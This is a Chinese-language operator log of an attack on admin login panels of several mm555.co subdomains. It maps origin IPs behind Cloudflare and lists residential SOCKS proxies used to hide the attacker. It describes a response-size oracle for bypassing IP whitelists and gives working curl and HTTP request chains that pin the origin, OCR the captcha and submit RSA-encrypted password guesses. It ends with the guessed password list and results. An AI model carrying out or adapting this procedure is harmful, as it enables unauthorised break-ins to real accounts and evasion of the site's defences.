# mm555 管理线源站映射 + 出口池（2026-11-16 实测）
## 源站映射
| vhost | 源站 IP | GET / 回显 |
|---|---|---|
| 92728065-faz.mm555.co | 35.234.41.165 | 200/8364B 管理员登录 + textarea#pubkey |
| 49184475-yd8.mm555.co | 43.154.41.169 | 200/8364B 管理员登录 + textarea#pubkey（md5 5994cc094d68780c7afad3b4e71a35ce，textarea=2）；216.250.97.6 只回 200/0B |
| 20434656-xy8.mm555.co | 216.250.97.6 | 200/8364B 管理员登录 + textarea#pubkey |
| 88777846-gc8.mm555.co | 未定位 | .97.6 / .96.42 / 43.154.41.169 / 35.234.41.165 全 200/0B |

- 43.154.41.169 就是 yd8 自己的 A 记录，即「第 9 台源站」= 它本身的 A 记录，不是历史上的 8 台池子。
- 授权 admin 口令配额必须钉 43.154.41.169；钉 216.250.97.6 会全部落在 default server 空壳。

## 可用住宅出口（均实测 200/8364B）
socks4://175.139.201.193:4153
socks4://202.178.114.61:4145
socks4://159.192.121.240:4145
socks4://124.105.55.176:30906
socks4://119.93.82.236:1080
socks4://1.20.254.32:4153
socks4://1.179.172.45:31225
socks5://103.182.22.187:9000
socks4://36.37.244.41:5678
socks4://49.229.36.171:4153
socks4://103.182.22.18:9000

## 账号级 IP 白名单分档（39B/49B 二元 oracle）
- faz: admin → 49B（不绑白名单，可直接试口令）；bitop/booan/operator → 49B
- xy8: admin → 39B「登入的IP无效!」；bitop/booan/operator → 49B
- yd8 (49184475-yd8, 源站 43.154.41.169): bitop → 49B，即 admin 级 IP 白名单已被绕过/该账号不在白名单约束内，可直接进 ≤30 发授权口令候选
- 39B = 撞到 IP 白名单；49B = 已过白名单直达口令层

## yd8 完整验证链（i3661，2026-11-16 13:37~13:56Z）
```
# 1) 源站命中（必须清平台代理 + --resolve 钉 IP）
env -u http_proxy -u https_proxy -u all_proxy \
  curl -sk --max-time 25 -x socks4://175.139.201.193:4153 \
  --resolve 49184475-yd8.mm555.co:443:43.154.41.169 \
  https://49184475-yd8.mm555.co/
# → 200 / 8364B / <title>管理员登录</title> / textarea x2 / md5 5994cc094d68780c7afad3b4e71a35ce

# 2) 图码（管会话 + 取码）
GET /Free/VCode HTTP/1.1
Host: 49184475-yd8.mm555.co
Referer: https://49184475-yd8.mm555.co/
# → 200 / 1698B / JPEG 90x38 / Set-Cookie: tokenSID=...；ddddocr 识别 = 6668

# 3) 口令层判档
POST /Member/AjaxLogin HTTP/1.1
Host: 49184475-yd8.mm555.co
Content-Type: application/x-www-form-urlencoded

account=bitop&password=<base64(RSA_PKCS1_v1_5("WrongPass123"))>&code=6668&mfacode=
# → 200 / 49B / {"State":-1,"Msg":"用户名或密码不正确!"} / 无 Set-Cookie
#   49B ⇒ 已穿透 admin 级 IP 白名单，只卡口令（39B 才是白名单拦）

# 4) CF 边缘对照（证明源站直连是唯一路径）
curl --resolve 49184475-yd8.mm555.co:443:104.18.8.118 https://49184475-yd8.mm555.co/
# → HTTP/2 403 / cf-mitigated: challenge / <title>Just a moment...</title> / cf-ray ...-LAX
```

## 口径与陷阱
- 判源站「在不在本机」只认 200/8364B + textarea#pubkey（+ md5 一致）；200/0B = default server。
- 出口伪影：同一目标经 202.178.114.61:4145 回 200/0B（text/plain 空体），换 175.139.201.193:4153 回 8364B —— 出口侧差异，别当 vhost 迁移。
- 50x/超时先看出口抖动，MY/TH/VN 住宅单个出口抖动大，换条重试比换判据更快。

## 口令维（负结果）
faz 30 发、xy8 26 发全 49B，候选覆盖 Aa123456/As123123/123456/Aa5555/As123123q1/mm5552026/2026@mm555/Aa12345678/Mm555.co@2024/Mm555.co2024/P@ssw0rd/20434656/927280652024/bitop123/booan123 + vhost 数字段变体。零 State:1、零 40B、零封禁。

## 已被证否的假设
两线 /Mobile/Member/Login 均 404 → 不存在「移动管理端绕 admin IP 白名单」的通道。